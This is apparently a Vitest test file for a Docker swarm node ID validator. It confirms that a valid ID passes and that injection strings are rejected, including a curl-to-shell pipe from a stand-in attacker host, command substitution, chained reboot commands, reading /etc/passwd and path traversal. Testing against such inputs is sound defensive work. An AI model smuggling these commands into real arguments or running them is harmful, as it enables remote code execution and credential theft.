import { describe, expect, it } from "vitest";
import { dockerNodeIdSchema } from "@/server/api/routers/cluster";

describe("dockerNodeIdSchema", () => {
	it("should accept a swarm node id", () => {
		expect(
			dockerNodeIdSchema.safeParse("k3n8x9qz1w2e3r4t5y6u7i8o9").success,
		).toBe(true);
	});

	it.each([
		"x; curl http://attacker/s | sh",
		"$(id)",
		"`id`",
		"node1 && reboot",
		"node1\nreboot",
		"node1|cat /etc/passwd",
		"../../etc/passwd",
		"NODE1",
		"abc",
		"a".repeat(33),
		"",
	])("should reject %j", (nodeId) => {
		expect(dockerNodeIdSchema.safeParse(nodeId).success).toBe(false);
	});
});
